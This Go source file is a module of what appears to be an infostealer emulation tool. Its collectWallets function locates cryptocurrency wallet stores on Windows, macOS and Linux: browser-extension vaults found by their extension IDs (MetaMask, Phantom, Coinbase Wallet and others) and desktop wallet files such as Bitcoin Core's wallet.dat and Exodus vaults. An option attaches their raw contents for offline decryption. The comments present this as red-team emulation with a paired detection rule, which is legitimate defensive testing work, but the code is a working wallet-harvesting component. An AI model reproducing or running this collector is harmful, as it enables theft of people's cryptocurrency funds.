package harvest

import (
	"context"
	"os"
	"path/filepath"
	"runtime"
)

// collectWallets locates cryptocurrency-wallet artifacts — the "crypto-wallet
// sweep" stage of the commodity-infostealer TTP emulation (T1005 / T1552.001).
//
// Like collectBrowser it is LOCATE + exfil-for-offline: it never decrypts a
// wallet on the host (no wallet-daemon RPC, no keystore-unlock calls) and never
// scrapes seed phrases out of memory. It reports the on-disk wallet stores and,
// with Full, attaches their raw bytes for OFFLINE analysis. That keeps the
// host-side footprint to plain file reads — the same primitives a defender can
// watch for (paired: detection/sigma/infostealer_crypto_wallet_access.yml).
//
// Two families are swept:
//   - Browser-extension wallets (MetaMask, Phantom, …): each lives under a
//     Chromium profile's "Local Extension Settings/<extID>" (a LevelDB vault)
//     keyed by the well-known extension ID.
//   - Desktop wallet apps (Exodus, Electrum, Bitcoin Core, Atomic, …): a
//     wallet file or vault directory under the per-OS app-data root.
func collectWallets(ctx context.Context, opt Options) ([]Finding, error) {
	home := homeDir()
	if home == "" {
		return nil, nil
	}
	var out []Finding

	// ── Browser-extension wallets ──────────────────────────────────────────
	// Reuse the Chromium roots/profiles the browser collector already knows.
	for _, base := range chromiumUserDataDirs(home) {
		if err := ctx.Err(); err != nil {
			return out, err
		}
		for _, profile := range chromiumProfiles(base) {
			for _, ext := range extensionWallets {
				dir := filepath.Join(profile, "Local Extension Settings", ext.id)
				if dirExists(dir) {
					out = append(out, dirArtifacts(CollectorWallets, "ext_wallet_vault", dir,
						ext.name+" extension vault (LevelDB) — decrypt offline", opt)...)
				}
			}
		}
	}

	// ── Desktop wallet apps ────────────────────────────────────────────────
	for _, w := range desktopWalletPaths(home) {
		if err := ctx.Err(); err != nil {
			return out, err
		}
		if fileExists(w.path) {
			out = append(out, artifactFinding(CollectorWallets, "desktop_wallet", w.path,
				w.label+" — decrypt offline", true, opt))
			continue
		}
		if dirExists(w.path) {
			out = append(out, dirArtifacts(CollectorWallets, "desktop_wallet", w.path,
				w.label+" — decrypt offline", opt)...)
		}
	}

	return out, nil
}

// extensionWallets are the browser-extension crypto wallets keyed by their
// stable Chrome/Edge extension ID (the vault dir name).
var extensionWallets = []struct {
	name string
	id   string
}{
	{"MetaMask", "nkbihfbeogaeaoehlefnkodbefgpgknn"},
	{"MetaMask (Edge)", "ejbalbakoplchlghecdalmeeeajnimhm"},
	{"Phantom", "bfnaelmomeimhlpmgjnjophhpkkoljpa"},
	{"Coinbase Wallet", "hnfanknocfeofbddgcijnmhnfnkdnaad"},
	{"Binance Wallet", "fhbohimaelbohpjbbldcngcnapndodjp"},
	{"TronLink", "ibnejdfjmmkpcnlpebklmnkoeoihofec"},
	{"Trust Wallet", "egjidjbpglichdcondbcbdnbeeppgdph"},
	{"Keplr", "dmkamcknogkgcdfhhbddcghachkejeap"},
}

// desktopWalletPaths returns candidate desktop-wallet files/dirs for the OS.
func desktopWalletPaths(home string) []struct {
	label string
	path  string
} {
	type wp = struct {
		label string
		path  string
	}
	var out []wp
	add := func(label string, parts ...string) { out = append(out, wp{label, filepath.Join(parts...)}) }

	switch runtime.GOOS {
	case "windows":
		roaming := os.Getenv("APPDATA")
		if roaming == "" {
			roaming = filepath.Join(home, "AppData", "Roaming")
		}
		add("Exodus wallet vault", roaming, "Exodus", "exodus.wallet")
		add("Electrum wallets", roaming, "Electrum", "wallets")
		add("Bitcoin Core wallet.dat", roaming, "Bitcoin", "wallet.dat")
		add("Atomic wallet vault", roaming, "atomic", "Local Storage", "leveldb")
		add("Ledger Live data", roaming, "Ledger Live")
	case "darwin":
		app := filepath.Join(home, "Library", "Application Support")
		add("Exodus wallet vault", app, "Exodus", "exodus.wallet")
		add("Electrum wallets", app, "Electrum", "wallets")
		add("Bitcoin Core wallet.dat", home, "Library", "Application Support", "Bitcoin", "wallet.dat")
		add("Atomic wallet vault", app, "atomic", "Local Storage", "leveldb")
		add("Ledger Live data", app, "Ledger Live")
	default: // linux
		add("Exodus wallet vault", home, ".config", "Exodus", "exodus.wallet")
		add("Electrum wallets", home, ".electrum", "wallets")
		add("Bitcoin Core wallet.dat", home, ".bitcoin", "wallet.dat")
		add("Atomic wallet vault", home, ".config", "atomic", "Local Storage", "leveldb")
		add("Ledger Live data", home, ".config", "Ledger Live")
	}
	return out
}
